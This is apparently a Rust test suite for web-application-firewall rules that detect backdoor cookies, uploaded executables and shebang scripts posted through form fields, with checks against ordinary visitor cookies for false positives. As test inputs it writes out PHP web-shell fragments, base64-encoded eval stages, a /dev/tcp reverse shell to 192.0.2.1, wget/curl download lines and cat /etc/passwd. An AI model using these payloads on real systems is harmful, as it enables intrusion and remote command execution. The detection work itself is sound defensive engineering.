//! CFM's rules 449 (a cookie that commands a backdoor), 450 (a program uploaded) and 451 (a script saved
//! through a field). No Lua was ever behind these. The cookies are those of published samples: Sucuri's
//! "Assemble the Cookies" (names of functions in pieces, a base64 stage) and the family that wants
//! `array<how many cookies>` among them.

use std::cell::RefCell;
use std::fmt::Write as _;
use std::rc::Rc;

use cfm_body::markers::Needles;
use cfm_body::{Limits, Policy, Scanner, Tap};
use cfm_waf::{Asked, Body, BodyStatus, Part, Request, RuleSet, Whole};

const COOKIE: &str = include_str!("fixtures/rule-449.json");
const UPLOAD: &str = include_str!("fixtures/rule-450.json");
const FIELD: &str = include_str!("fixtures/rule-451.json");

fn load(rules: &[&str]) -> RuleSet {
    let s = RuleSet::load(format!(r#"{{"version": 1, "window": 32768, "rules": [{}]}}"#, rules.join(",")).as_bytes());
    assert!(s.error.is_none() && s.not_loaded.is_empty(), "{}", s.summary());
    s
}

fn b64(s: &[u8]) -> String {
    const OF: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for c in s.chunks(3) {
        let n = u32::from(c[0]) << 16 | u32::from(*c.get(1).unwrap_or(&0)) << 8 | u32::from(*c.get(2).unwrap_or(&0));
        for i in 0..4 {
            out.push(if i > c.len() { '=' } else { char::from(OF[(n >> (18 - 6 * i) & 63) as usize]) });
        }
    }
    out
}

/// `%xx` of every byte.
fn enc(s: &[u8]) -> String {
    s.iter().fold(String::new(), |mut o, b| {
        write!(o, "%{b:02x}").unwrap();
        o
    })
}

/// As `rawurlencode` and `setcookie` write a value.
fn sent(s: &[u8]) -> String {
    s.iter().fold(String::new(), |mut o, b| {
        if b.is_ascii_alphanumeric() || b"-_.~".contains(b) { o.push(char::from(*b)) } else { write!(o, "%{b:02X}").unwrap() }
        o
    })
}

fn hex(s: &[u8]) -> String {
    enc(s).replace('%', "")
}

/// The hits of a request; the look at what can match changes nothing.
fn ask(method: &str, ct: &str, cookie: &str, body: &[u8]) -> String {
    thread_local!(static SET: RuleSet = load(&[COOKIE, FIELD]));
    let headers: &[(&[u8], &[u8])] = &[(b"Content-Type", ct.as_bytes())];
    let q = Asked {
        method: method.as_bytes(),
        uri: Some(b"/wp-content/plugins/a/b.php"),
        query: Some(b""),
        cookie: Some(cookie.as_bytes()),
        body: Some(body),
        body_budget: 8192,
        headers: if ct.is_empty() { &[] } else { headers },
        ..Asked::default()
    };
    SET.with(|s| {
        let (a, each) = (s.ask(&q), s.ask_each(&q, cfm_waf::request::BUDGET));
        assert!(a.faults.is_empty() && a.unread.is_empty() && a.hits == each.hits, "{a:?}\n{each:?}");
        let hits: Vec<String> = a.hits.iter().map(|h| format!("{}:{}", h.id, h.tag)).collect();
        if hits.is_empty() { "-".into() } else { hits.join(" ") }
    })
}

fn cookie(c: &str) -> String {
    ask("GET", "", c, b"")
}

const FORM: &str = "application/x-www-form-urlencoded";
const JSON: &str = "application/json";

#[test]
fn cookies_of_published_backdoors() {
    // Sucuri, 2020: the names in pieces, and U on its own
    let u = "ZXZhbChiYXNlNjRfZGVjb2RlKCRfUkVRVUVTVFsnY21kJ10pKTs=";
    assert_eq!(cookie(&format!("Q=create_; J=function; St=base; V=64_; x=decode; U={u}")), "449:FUNC");
    assert_eq!(cookie(&format!("U={u}")), "449:B64_PHP");
    // the author's other way to cut them
    assert_eq!(cookie("Q=creat; J=e_function"), "449:FUNC");
    // eleven cookies by number, one of which says so
    assert_eq!(cookie("20=a; 21=b; 77=array11; 5=c"), "449:COUNT");
    assert_eq!(cookie("20=a; 21=b; 77=array11"), "449:COUNT");
    assert_eq!(cookie("86=base64_; 41=decode"), "449:FUNC");
}

#[test]
fn what_a_cookie_may_carry() {
    let php = b"<?php system($_GET[0]);";
    for (v, tag) in [
        (sent(php), "PHP"),
        (sent(b"eval($_POST['x']);"), "PHP"),
        (sent(b64(php).as_bytes()), "B64_PHP"),
        (b64(php).trim_end_matches('=').into(), "B64_PHP"),
        (sent(b64(b64(php).as_bytes()).as_bytes()), "B64B64_PHP"),
        (sent(b64(b"shell_exec").as_bytes()), "B64_FUNC"),
        (sent(b64(b"cd /tmp; wget http://192.0.2.1/x.py").as_bytes()), "B64_SHELL"),
        (sent(b64(b64(b"bash -i >& /dev/tcp/192.0.2.1/9 0>&1").as_bytes()).as_bytes()), "B64B64_SHELL"),
        (hex(php), "HEX_PHP"),
        (hex(php).to_uppercase(), "HEX_PHP"),
        (hex(b"base64_decode"), "HEX_PHP"),
        (sent(b"python3 -c 'import os'"), "SHELL"),
        (sent(b"/bin/sh -c id"), "SHELL"),
        ("eval($_POST[0])".into(), "PHP"),
        ("eval($_POST%5B0%5D)".into(), "PHP"),
        ("curl+http%3A%2F%2F192.0.2.1%2Fa".into(), "SHELL"),
        ("PassThru".into(), "FUNC"),
        ("gzinflate".into(), "FUNC"),
    ] {
        assert_eq!(cookie(&format!("a=1; k={v}; z=2")), format!("449:{tag}"), "{v}");
        // of a POST too, whose body says nothing
        assert_eq!(ask("POST", FORM, &format!("k={v}"), b"a=1"), format!("449:{tag}"), "{v}");
    }
}

/// The same words, however they are written. As `curl -b` sends them (a space is a space), as `setcookie` does, as a
/// form does, in base64 behind one, two and three other bytes, in base64 twice, in hex.
#[test]
fn each_way_to_write_a_word() {
    let (php, shell) = (["base64_decode('x')", "shell_exec('id')", "$_POST['a']", "$_REQUEST[a]", "gzinflate($a)"], ["cat </dev/tcp/192.0.2.1/9", "/bin/bash -i", "wget http://a.gr/x", "curl http://a.gr/x"]);
    let more_php = ["create_function('', $a)", "passthru('id')", "proc_open($a)", "file_put_contents($a)", "@eval($_GET[0])", "$_COOKIE[a]"];
    let more_shell = ["/bin/sh -c id", "/bin/sh a.sh", "python -c 'import os'", "python3 -c 'import os'", "cat /etc/passwd", "chmod +x a", "uname -a"];
    let kinds = [("PHP", php.to_vec(), true), ("SHELL", shell.to_vec(), true), ("PHP", more_php.to_vec(), false), ("SHELL", more_shell.to_vec(), false)];
    for (kind, words, twice) in kinds {
        for w in words {
            let hit = |v: &str, tag: String| assert_eq!(cookie(&format!("a=1; k={v}; z=1")), format!("449:{tag}"), "{w}: {v}");
            hit(&format!("x {w}"), kind.into());
            hit(&sent(format!("x {w}").as_bytes()), kind.into());
            hit(&sent(format!("x {w}").as_bytes()).replace("%20", "+"), kind.into());
            for before in ["..", "...", "...."] {
                let one = b64(format!("{before}{w} ....").as_bytes());
                hit(&sent(one.as_bytes()), format!("B64_{kind}"));
                if twice {
                    hit(&sent(b64(one.as_bytes()).as_bytes()), format!("B64B64_{kind}"));
                }
            }
        }
    }
    for w in ["/dev/tcp/", "/bin/sh", "wget http://a.gr"] {
        assert_eq!(cookie(&format!("k={}", hex(w.as_bytes()))), "449:HEX_SHELL", "{w}");
    }
    for w in ["system('id')", "assert($a)", "gzinflate($a)", "$_COOKIE[0]", "proc_open($a)", "file_put_contents($a)"] {
        assert_eq!(cookie(&format!("k={}", hex(w.as_bytes()))), "449:HEX_PHP", "{w}");
    }
    for w in ["gzuncompress", "gzdecode", "pcntl_exec", "call_user_func", "move_uploaded_file", "assert"] {
        assert_eq!(cookie(&format!("k={}", b64(w.as_bytes()).trim_end_matches('='))), "449:B64_FUNC", "{w}");
    }
}

/// The order is the rule's: what a whole cookie is before what stands in one.
#[test]
fn which_tag_is_told() {
    let code = b64(b"<?php x();");
    assert_eq!(cookie(&format!("U={code}; 77=array11")), "449:COUNT");
    assert_eq!(cookie(&format!("77=array11; U={code}")), "449:COUNT");
    assert_eq!(cookie(&format!("a={}; b=eval($x)", b64(b"shell_exec"))), "449:B64_FUNC");
    assert_eq!(cookie(&format!("U={code}; b=eval($x)")), "449:PHP");
}

/// What browsers send to the sites: sessions, consents, carts, settings, tokens.
#[test]
fn cookies_of_visitors() {
    let session = b64(br#"{"iv":"q1w2","value":"3e4r/+5t","mac":"0a1b2c","tag":""}"#);
    let cart = b64(br#"{"items":[{"id":12,"name":"Open system assert"}],"evaluated":true}"#);
    for v in [
        "PHPSESSID=0a1b2c3d4e5f60718293a4b5c6d7e8f9".into(),
        "theme=system; lang=el; view=array; mode=function; color=decode; n=base; list=array[]".into(),
        "sort=open; tab=exec; q=evaluation; a=base64; b=create; c=popup; d=gz; e=assertion; f=arrays12; g=array1234".into(),
        "_ga=GA1.1.123456789.1735600000; _fbp=fb.1.1735600000000.123456789".into(),
        "wordpress_logged_in_0a1b=admin%7C1767225600%7CAbCdEf0123%7C0a1b2c".into(),
        "OptanonConsent=isGpcEnabled=0&datestamp=Wed+Dec+30+2026&groups=C0001%3A1%2CC0002%3A0".into(),
        "sbjs_current=typ%3Dorganic%7C%7C%7Csrc%3Dgoogle%7C%7C%7Ctrm%3D%28none%29".into(),
        "last=https%3A%2F%2Fa.gr%2Fbin%2Fshoes%3Fq%3Dcurl%2Bcream".into(),
        format!("laravel_session={}", sent(session.as_bytes())),
        format!("cart={}", sent(cart.as_bytes())),
        format!("h={}", hex(b"0123456789 a plain text")),
        "sbjs_first_add=fd%3D2026-12-30%7C%7C%7Cep%3Dhttps%3A%2F%2Fa.gr%2Fkb%2Fenable-shell_exec-php%2F".into(),
        "q=medieval%28art%29; r=medieval(art); s=assert(ion)".into(),
        "u=https%3A%2F%2Fa.gr%2Fblog%2Fbin%2Fbash-scripting; v=/usr/bin/bashful; w=/bin/shoes".into(),
        "theme=c3lzdGVt; t=ZGFyaw==".into(),
        // a Laravel cookie by chance: the short needles of `$_GET[` are left out for these
        "xsrf=eyJpdiI6InZhbHVlIjoiUkZSMFZVd3dhMlE0Um1neUlp; y=RFR0VUwwa2Q4RmgyIi; z=kx0dfvf".into(),
        "jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2ln; e=; =x; ;;".into(),
    ] {
        assert_eq!(cookie(&v), "-", "{v}");
    }
}

/// Letters sent as `%xx` are what nobody's browser does and this rule does not undo: it looks at the header as it
/// was sent, once, for every visitor has cookies.
#[test]
fn a_cookie_encoded_letter_by_letter_is_not_read() {
    assert_eq!(cookie(&format!("k={}", enc(b"<?php phpinfo();"))), "-");
}

/// XORed cookies hold no word: the rule says nothing, and its text says so.
#[test]
fn a_cookie_with_a_key_is_not_read() {
    let x: Vec<u8> = b"a:2:{s:2:\"ak\";s:1:\"k\";s:1:\"d\";s:9:\"phpinfo()\";}".iter().zip(b"a7a529cf-3f28".iter().cycle()).map(|(a, b)| a ^ b).collect();
    assert_eq!(cookie(&format!("k={}", enc(b64(&x).as_bytes()))), "-");
}

#[test]
fn a_script_in_a_field() {
    let py = b"#!/usr/bin/env python3\nimport os\n";
    for (v, tag) in [
        (&py[..], "SCRIPT"), (b"#!/bin/sh\nid\n", "SCRIPT"), (b"#! /usr/bin/perl -w\n", "SCRIPT"), (b"\xef\xbb\xbf#!/bin/bash\n", "SCRIPT"),
        (b"#!/usr/bin/env -S python3 -u\n", "SCRIPT"), (b"#!/usr/local/bin/python3.12\n", "SCRIPT"), (b"#!/bin/sh", "SCRIPT"), (b"#!/opt/alt/python311/bin/python3\n", "SCRIPT"), (b"#!/usr/local/cpanel/3rdparty/bin/perl\n", "SCRIPT"),
        (b"#!/bin/ash\n", "SCRIPT"), (b"#!/bin/busybox sh\n", "SCRIPT"), (b"#!/usr/bin/php -q\n", "SCRIPT"), (b"#!//bin/sh\n", "SCRIPT"), (b"#!/usr/bin/env -S PATH=/tmp python3\n", "SCRIPT"),
        (b64(b"#!/opt/alt/python311/bin/python3\n").as_bytes(), "B64_SCRIPT"),
        (b64(py).as_bytes(), "B64_SCRIPT"), (b64(b"\x7fELF\x02\x01\x01\0\0\0").as_bytes(), "B64_ELF"),
    ] {
        let want = format!("451:{tag}");
        // elFinder saves a file so
        assert_eq!(ask("POST", FORM, "", format!("cmd=put&target=l1_eA&content={}", enc(v)).as_bytes()), want, "{v:?}");
        let part = [b"--B\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n", v, b"\r\n--B--\r\n"].concat();
        assert_eq!(ask("POST", "multipart/form-data; boundary=B", "", &part), want, "{v:?}");
    }
    let body = br##"{"path": "a.txt", "data": "#!\/bin\/bash\nid"}"##;
    assert_eq!(ask("POST", JSON, "", body), "451:SCRIPT");
    for v in ["see #!/bin/sh", "#!important", "#1 shop", "#!/path/route", "#!/shop/shoes", "text\n#!/bin/sh\n", "#!", "IyEv", "#!/bin/shoes"] {
        assert_eq!(ask("POST", FORM, "", format!("content={}", enc(v.as_bytes())).as_bytes()), "-", "{v}");
    }
}

/// An upload through cfm_body's scanner, as the module does it.
fn upload(set: &RuleSet, body: &[u8], n: usize) -> String {
    let ct = b"multipart/form-data; boundary=b";
    let headers: &[(&[u8], &[u8])] = &[(b"Content-Type", ct)];
    let needs = set.needs(b"POST", headers);
    let needles = Needles::new();
    let limits = Limits { php_max_file_uploads: Limits::ALL_FILES, ..Limits::default() };
    let whole = Whole::new(set, b"POST", headers).map(|w| Rc::new(RefCell::new(w)));
    let mut s = Scanner::new(&needles, ct, limits, Policy::default()).with_ranges(needs.capture as u64);
    if let Some(w) = whole.clone() {
        s = s.with_tap(move |t| match t {
            Tap::Part { inside, file, name, class } => w.borrow_mut().part(inside, file, name, class.name()),
            Tap::Bytes { inside, at, bytes } => w.borrow_mut().bytes(inside, at, bytes),
        });
    }
    body.chunks(n).for_each(|c| s.feed(c));
    let facts = s.finish();
    let parts: Vec<Part> = (facts.ranges.iter())
        .map(|r| Part { file: r.file, name: &r.name, filename: &r.filename, ct: &r.ct, class: r.class.name(), start: r.start as usize, end: r.end as usize })
        .collect();
    let whole = whole.as_ref().map(|w| w.borrow());
    let req = Request {
        method: b"POST",
        headers,
        raw: &body[..body.len().min(needs.capture)],
        body_len: body.len() as u64,
        body: Body::Parts(&parts),
        body_status: BodyStatus::Ok,
        whole: whole.as_deref(),
    };
    let (hits, nr) = set.eval_within(&req, cfm_waf::BUDGET);
    assert!(nr.is_empty(), "{nr:?}");
    let hits: Vec<String> = hits.iter().map(|h| format!("{}:{}", h.id, h.tag)).collect();
    if hits.is_empty() { "-".into() } else { hits.join(" ") }
}

fn file(name: &str, content: &[u8]) -> Vec<u8> {
    let head = format!("--b\r\nContent-Disposition: form-data; name=\"upload[]\"; filename=\"{name}\"\r\nContent-Type: application/octet-stream\r\n\r\n");
    [head.as_bytes(), content, b"\r\n"].concat()
}

#[test]
fn a_program_uploaded() {
    let s = load(&[UPLOAD]);
    let (elf, py) = (&b"\x7fELF\x02\x01\x01\0\0\0\0\0"[..], &b"import os\nprint(1)\n"[..]);
    for (name, content, want) in [
        ("x.py", py, "450:NAME_PY"),
        ("X.PY", py, "450:NAME_PY"),
        ("x.pyc", b"\x6f\x0d\x0d\x0a", "450:NAME_PY"),
        ("a.so", b"x", "450:NAME_SO"),
        ("a.ko", b"x", "450:NAME_SO"),
        ("a.zsh", b"x", "450:NAME_SH"),
        ("a.rb", b"x", "450:NAME_RB"),
        ("a.run", b"x", "450:NAME_ELF"),
        // under another name
        ("a.so", elf, "450:ELF"),
        ("photo.jpg", elf, "450:ELF"),
        ("defunct", elf, "450:ELF"),
        ("notes.txt", b"#!/usr/bin/python3\nimport os", "450:SCRIPT"),
        ("notes.txt", b"\xef\xbb\xbf#!/bin/bash\nid", "450:SCRIPT"),
        ("run", b"#!/opt/alt/python311/bin/python3\n", "450:SCRIPT"),
        ("photo.jpg", b"\xff\xd8\xff\xe0 #!/bin/sh \x7fELF", "-"),
        ("notes.txt", b"how to: #!/bin/sh", "-"),
        ("a.elf.txt", b"x", "-"),
        ("happy", b"x", "-"),
        ("also", b"x", "-"),
        ("a.pdf", b"%PDF-1.7", "-"),
        ("a.css", b"#!/x", "-"),
        ("", b"", "-"),
    ] {
        let body = [&file(name, content)[..], b"--b--\r\n"].concat();
        for n in [1, 7, usize::MAX] {
            assert_eq!(upload(&s, &body, n), want, "{name} {content:?}");
        }
        // behind another file
        let body = [&file("a.jpg", b"\xff\xd8\xff\xe0")[..], &body].concat();
        assert_eq!(upload(&s, &body, usize::MAX), want, "{name} behind another");
    }
    // a field is no file, whatever it holds
    let field = b"--b\r\nContent-Disposition: form-data; name=\"x.py\"\r\n\r\nx.py\r\n--b--\r\n";
    assert_eq!(upload(&s, field, usize::MAX), "-");
}

/// Known: a file that begins past the window is not read.
#[test]
fn a_program_behind_a_long_field() {
    let s = load(&[UPLOAD]);
    let pad = [b"--b\r\nContent-Disposition: form-data; name=\"p\"\r\n\r\n", &vec![b'a'; 40_000][..], b"\r\n"].concat();
    assert_eq!(upload(&s, &[&pad[..], &file("x.py", b"x"), b"--b--\r\n"].concat(), usize::MAX), "-");
}

/// Every visitor has cookies, so what rule 449 costs is paid on every page: it takes no cookie apart and undoes no
/// encoding. A first draft that did took as long as all the other rules together.
#[test]
fn a_visitors_cookies_are_looked_at_as_they_are() {
    let legs = COOKIE.split("\"where\": ").skip(1);
    assert_eq!(legs.clone().count(), 2);
    for l in legs {
        assert!(l.starts_with("[{\"t\": \"cookie\"}], \"tf\": [\"lowercase\"]"), "{}", &l[..80]);
    }
}

/// The dearest cookies and fields a request can bring still leave every rule answered in good time.
#[test]
fn what_it_costs_at_worst() {
    let long = |one: &str, n: usize| one.repeat(n / one.len());
    let start = std::time::Instant::now();
    for c in [long("a=6576616c; ", 16_000), format!("k={}", long("6576616c28", 16_000)), format!("k={}g", long("6576616c28", 16_000)), format!("k={}", b64(long("64_", 12_000).as_bytes())), long("k=IyEvYmlu; ", 16_000)] {
        cookie(&c);
    }
    for b in [long("a=%23!/usr/bin/env%20-S%20&", 32_000), format!("a=%23!/usr/bin/env{}", long("%20-S", 32_000)), format!("a=%23!{}/x", long("%20", 32_000))] {
        ask("POST", FORM, "", b.as_bytes());
    }
    let s = load(&[UPLOAD]);
    for c in [long("#!", 32_000), format!("#!{}", long("a/", 32_000)), format!("#!/bin/env{}", long(" -S", 32_000)), format!("#!/bin/env{}", long(" A=b", 32_000))] {
        upload(&s, &[&file("a", c.as_bytes())[..], b"--b--\r\n"].concat(), usize::MAX);
    }
    // a few ms with --release, and a debug build ten times that; a pattern that runs away would be seconds
    assert!(start.elapsed().as_millis() < 500, "{:?}", start.elapsed());
}

/// Rules on arguments share a budget, spent in the file's order. One that only logs and stands before one that blocks
/// could leave that unread, and then rule 614 challenges: so 451 stands behind 10049 in CFM's file.
#[test]
fn it_takes_no_other_rules_budget() {
    let Ok(cfm) = std::env::var("CFM_WAF_LUA") else {
        eprintln!("not run: CFM_WAF_LUA is not set (make test-rust sets it)");
        return;
    };
    let s = RuleSet::load(&std::fs::read(format!("{cfm}/configs/cfm-waf.rules")).expect("CFM's rules"));
    assert!(s.error.is_none() && s.not_loaded.is_empty(), "{}", s.summary());
    let numbers = format!("[{}]", "1,".repeat(16_000).trim_end_matches(','));
    let module = format!("module=advancedpopupcreator&q={}", "x&".repeat(4_000));
    for (ct, query, body) in [(FORM, "", "a&".repeat(16_384)), (FORM, "", "a=1&".repeat(8_192)), (FORM, "", "=&".repeat(16_384)), (JSON, &module[..], numbers)] {
        let headers: &[(&[u8], &[u8])] = &[(b"Content-Type", ct.as_bytes())];
        let q = Asked { method: b"POST", uri: Some(b"/wp-admin/admin-ajax.php"), query: Some(query.as_bytes()), body: Some(body.as_bytes()), body_budget: 8192, headers, ..Asked::default() };
        let unread = s.ask(&q).unread;
        assert!(!unread.contains(&10049), "{ct} {}: {unread:?}", &body[..8]);
    }
}
